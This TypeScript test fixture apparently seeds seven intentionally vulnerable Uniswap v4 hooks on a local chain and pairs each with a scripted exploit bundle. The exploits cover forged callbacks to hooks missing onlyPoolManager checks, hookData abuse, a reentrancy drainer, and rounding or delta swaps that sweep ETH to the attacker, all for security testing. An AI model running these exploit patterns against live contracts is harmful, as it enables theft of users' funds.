import { concat, encodeAbiParameters, encodeDeployData, encodeFunctionData, getContractAddress, keccak256, pad, parseEther, toHex, zeroAddress, type Abi, type Address, type Hex } from "viem";
import { privateKeyToAccount } from "viem/accounts";
import type { BundleCall } from "../src/bundle";
import { expandPack } from "../src/packs";
import { PROBE, PROBE_LIQUIDITY, type PoolKey } from "../src/probe";
import type { Rule } from "../src/rules";
import lab from "../src/v4/artifacts.json";
import { artifact, CHAIN_ID, KEYS, send, type Chain } from "./chain";
import type { Scenario } from "./scenarios";

// Uniswap's PoolManager and V4Quoter as deployed on Robinhood Chain. `bun run fixtures` reads their code from the
// chain into fixtures/out.
type V4Code = { contracts: Record<"PoolManager" | "V4Quoter", { address: string; runtime: string }> };
const v4: V4Code = await Bun.file(new URL("../fixtures/out/v4/robinhood-chain.json", import.meta.url)).json();
export const MANAGER = v4.contracts.PoolManager.address as Address;
export const QUOTER = v4.contracts.V4Quoter.address as Address;
const CREATE2 = "0x4e59b44847b379578588920cA78FbF26c0B4956C" as Address;

const BEFORE_SWAP = 1 << 7, AFTER_SWAP = 1 << 6, AFTER_ADD = 1 << 10, BEFORE_REMOVE = 1 << 9, AFTER_REMOVE = 1 << 8;
const BEFORE_SWAP_DELTA = 1 << 3, AFTER_SWAP_DELTA = 1 << 2;
const DYNAMIC = 0x800000;
const RANGE = 887220;
const PRICE_ONE = 2n ** 96n;

export type HookScenario = Scenario & { bugClass: string; pool: PoolKey; hookFeeBps: number; breaks: string };

export const router = { abi: lab.SapperV4Router.abi as Abi, bytecode: lab.SapperV4Router.bytecode as Hex };
const fn = (abi: Abi, functionName: string, args: unknown[] = []) => encodeFunctionData({ abi, functionName, args: args as never });
const asTuple = (k: PoolKey) => ({ ...k, currency0: k.currency0 as Address, currency1: k.currency1 as Address, hooks: k.hooks as Address });

// The PoolManager and V4Quoter bytecode, at Robinhood Chain's addresses.
export async function installV4(chain: Chain) {
  await chain.test.setCode({ address: MANAGER, bytecode: v4.contracts.PoolManager.runtime as Hex });
  await chain.test.setCode({ address: QUOTER, bytecode: v4.contracts.V4Quoter.runtime as Hex });
}

// Deploys through the CREATE2 factory with a salt that puts the hook's permission flags in its address.
async function deployHook(chain: Chain, name: string, flags: number, args: unknown[]) {
  const a = await artifact("Hooks.sol", name);
  const init = encodeDeployData({ abi: a.abi, bytecode: a.bytecode.object, args: args as never });
  const hash = keccak256(init);
  for (let i = 0n; ; i++) {
    const salt = pad(toHex(i), { size: 32 });
    const address = getContractAddress({ from: CREATE2, opcode: "CREATE2", salt, bytecodeHash: hash });
    if ((BigInt(address) & 0x3fffn) !== BigInt(flags)) continue;
    const tx = await chain.wallet(0).sendTransaction({ to: CREATE2, data: concat([salt, init]) });
    await chain.pub.waitForTransactionReceipt({ hash: tx });
    return { address: address.toLowerCase() as Address, abi: a.abi };
  }
}

const routerCreate = (manager: Address, value: bigint): BundleCall => ({ create: encodeDeployData({ abi: router.abi, bytecode: router.bytecode, args: [manager] }), data: "0x", value: value.toString() });
const swapCall = (r: Address, key: PoolKey, zeroForOne: boolean, amountSpecified: bigint, hookData: Hex = "0x"): BundleCall => ({ to: r, data: fn(router.abi, "swap", [asTuple(key), zeroForOne, amountSpecified, hookData]), value: "0" });
const liquidityCall = (r: Address, key: PoolKey, delta: bigint, hookData: Hex = "0x"): BundleCall => ({ to: r, data: fn(router.abi, "modifyLiquidity", [asTuple(key), -RANGE, RANGE, delta, pad("0x0", { size: 32 }), hookData]), value: "0" });
const sweepEth = (r: Address, to: Address): BundleCall => ({ to: r, data: fn(router.abi, "sweep", [zeroAddress, to]), value: "0" });

// The seven seeded hooks on Robinhood Chain's Uniswap v4 addresses.
export async function seedHooks(chain: Chain): Promise<HookScenario[]> {
  await installV4(chain);
  const owner = privateKeyToAccount(KEYS[0]).address.toLowerCase() as Address;
  const token = await (async () => {
    const a = await artifact("Hooks.sol", "PoolToken");
    const hash = await chain.wallet(0).deployContract({ abi: a.abi, bytecode: a.bytecode.object });
    return { address: (await chain.pub.waitForTransactionReceipt({ hash })).contractAddress!.toLowerCase() as Address, abi: a.abi };
  })();

  // The owner's own router provides the pool's starting liquidity, as a team would before launch.
  const ownerRouter = await (async () => {
    const hash = await chain.wallet(0).deployContract({ abi: router.abi, bytecode: router.bytecode, args: [MANAGER] });
    return (await chain.pub.waitForTransactionReceipt({ hash })).contractAddress!.toLowerCase() as Address;
  })();
  await send(chain, 0, token.address, token.abi, "mint", [ownerRouter, parseEther("100000")]);

  async function pool(name: string, flags: number, fee: number, liquidity: bigint) {
    const hook = await deployHook(chain, name, flags, [MANAGER, owner]);
    const key: PoolKey = { currency0: zeroAddress, currency1: token.address, fee, tickSpacing: 60, hooks: hook.address };
    await chain.wallet(0).writeContract({ address: MANAGER, abi: [{ type: "function", name: "initialize", stateMutability: "nonpayable", inputs: [{ name: "key", type: "tuple", components: [{ name: "currency0", type: "address" }, { name: "currency1", type: "address" }, { name: "fee", type: "uint24" }, { name: "tickSpacing", type: "int24" }, { name: "hooks", type: "address" }] }, { name: "sqrtPriceX96", type: "uint160" }], outputs: [{ type: "int24" }] }], functionName: "initialize", args: [asTuple(key), PRICE_ONE] }).then((h) => chain.pub.waitForTransactionReceipt({ hash: h }));
    if (liquidity > 0n) {
      const hash = await chain.wallet(0).writeContract({ address: ownerRouter, abi: router.abi, functionName: "modifyLiquidity", args: [asTuple(key), -RANGE, RANGE, liquidity, pad("0x0", { size: 32 }), "0x"], value: liquidity * 2n });
      const r = await chain.pub.waitForTransactionReceipt({ hash });
      if (r.status !== "success") throw new Error(`liquidity for ${name} reverted`);
    }
    return { hook, key };
  }

  const scenario = (s: Omit<HookScenario, "rules" | "watchTokens">): HookScenario => {
    const pack = expandPack({ id: "uniswap-v4-hooks", pool: s.pool, hookFeeBps: s.hookFeeBps }, s.target, CHAIN_ID);
    if ("error" in pack) throw new Error(pack.error);
    return { ...s, rules: pack.rules as Rule[], watchTokens: pack.watchTokens };
  };
  const out: HookScenario[] = [];
  const created = (a: Address, nonce = 0n) => getContractAddress({ from: a, nonce }).toLowerCase() as Address;

  {
    const ownerL = parseEther("100");
    const { hook, key } = await pool("DynamicFeeHook", BEFORE_SWAP | AFTER_ADD | AFTER_REMOVE, DYNAMIC, ownerL);
    out.push(scenario({
      name: "dynamic fee hook", bugClass: "missing onlyPoolManager", breaks: "v4-pool-usable", target: hook.address, pool: key, hookFeeBps: 0,
      claim: { kind: "invariant", invariantId: "v4-pool-usable" },
      exploit: async (a) => [{ to: hook.address, data: fn(hook.abi, "afterAddLiquidity", [a, asTuple(key), { tickLower: 0, tickUpper: 0, liquidityDelta: -(ownerL + BigInt(PROBE_LIQUIDITY)), salt: pad("0x0", { size: 32 }) }, 0n, 0n, "0x"]), value: "0" }],
    }));
  }

  {
    const { hook, key } = await pool("SurchargeHook", BEFORE_SWAP | AFTER_SWAP, DYNAMIC, parseEther("100"));
    const forged = fn(hook.abi, "afterSwap", [PROBE, asTuple(key), { zeroForOne: true, amountSpecified: -1n, sqrtPriceLimitX96: 0n }, 0n, "0x"]);
    out.push(scenario({
      name: "surcharge hook", bugClass: "missing onlyPoolManager", breaks: "v4-swap-terms", target: hook.address, pool: key, hookFeeBps: 0,
      claim: { kind: "invariant", invariantId: "v4-swap-terms" },
      exploit: async () => Array.from({ length: 20 }, () => ({ to: hook.address, data: forged, value: "0" })),
    }));
  }

  {
    const { hook, key } = await pool("KeeperFeeHook", AFTER_SWAP | AFTER_SWAP_DELTA, 3000, parseEther("100"));
    const tag = encodeAbiParameters([{ type: "bytes32" }, { type: "uint256" }], [keccak256(toHex("keeper.fee")), 500_000n]);
    out.push(scenario({
      name: "keeper fee hook", bugClass: "access to hookData", breaks: "v4-hook-fee", target: hook.address, pool: key, hookFeeBps: 30,
      claim: { kind: "invariant", invariantId: "v4-hook-fee" },
      exploit: async (a) => [routerCreate(MANAGER, parseEther("1")), swapCall(created(a), key, true, -parseEther("0.001"), tag)],
    }));
  }

  {
    const { hook, key } = await pool("RebateHook", AFTER_SWAP, 3000, parseEther("1000"));
    await chain.wallet(0).sendTransaction({ to: hook.address, value: parseEther("4") });
    const drainer = await artifact("HookExploits.sol", "RebateDrainer");
    out.push(scenario({
      name: "rebate hook", bugClass: "reentrancy through callbacks", breaks: "eth", target: hook.address, pool: key, hookFeeBps: 0,
      claim: { kind: "balance", token: "eth" },
      exploit: async (a) => [
        { create: encodeDeployData({ abi: drainer.abi, bytecode: drainer.bytecode.object, args: [MANAGER, asTuple(key)] }), data: "0x", value: parseEther("30").toString() },
        { to: created(a), data: fn(drainer.abi, "run"), value: "0" },
      ],
    }));
  }

  {
    const { hook, key } = await pool("PegHook", BEFORE_SWAP | BEFORE_SWAP_DELTA, 3000, 0n);
    await chain.wallet(0).sendTransaction({ to: hook.address, value: parseEther("200") });
    await send(chain, 0, token.address, token.abi, "mint", [hook.address, parseEther("200")]);
    out.push(scenario({
      name: "peg hook", bugClass: "fee or delta rounding", breaks: "eth", target: hook.address, pool: key, hookFeeBps: 30,
      claim: { kind: "balance", token: "eth" },
      exploit: async (a) => {
        const r = created(a);
        return [routerCreate(MANAGER, parseEther("300")), swapCall(r, key, true, parseEther("100")), swapCall(r, key, false, parseEther("100")), sweepEth(r, a)];
      },
    }));
  }

  {
    const { hook, key } = await pool("OutputFeeHook", AFTER_SWAP | AFTER_SWAP_DELTA, 500, parseEther("1000"));
    await chain.wallet(0).sendTransaction({ to: hook.address, value: parseEther("20") });
    await send(chain, 0, token.address, token.abi, "mint", [hook.address, parseEther("20")]);
    out.push(scenario({
      name: "output fee hook", bugClass: "unchecked deltas", breaks: "eth", target: hook.address, pool: key, hookFeeBps: 100,
      claim: { kind: "balance", token: "eth" },
      exploit: async (a) => {
        const r = created(a);
        return [routerCreate(MANAGER, parseEther("50")), swapCall(r, key, true, parseEther("10")), swapCall(r, key, false, parseEther("10.15")), sweepEth(r, a)];
      },
    }));
  }

  {
    const { hook, key } = await pool("LedgerHook", AFTER_ADD | BEFORE_REMOVE, 3000, parseEther("100"));
    out.push(scenario({
      name: "ledger hook", bugClass: "access to hookData", breaks: "v4-lp-withdraw", target: hook.address, pool: key, hookFeeBps: 0,
      claim: { kind: "invariant", invariantId: "v4-lp-withdraw" },
      exploit: async (a) => {
        const r = created(a);
        const victim = encodeAbiParameters([{ type: "address" }], [PROBE]);
        return [routerCreate(MANAGER, parseEther("1")), swapCall(r, key, true, -1_000_000_000_000n), liquidityCall(r, key, 1_000_000_000n), liquidityCall(r, key, -1_000_000_000n, victim)];
      },
    }));
  }

  return out;
}
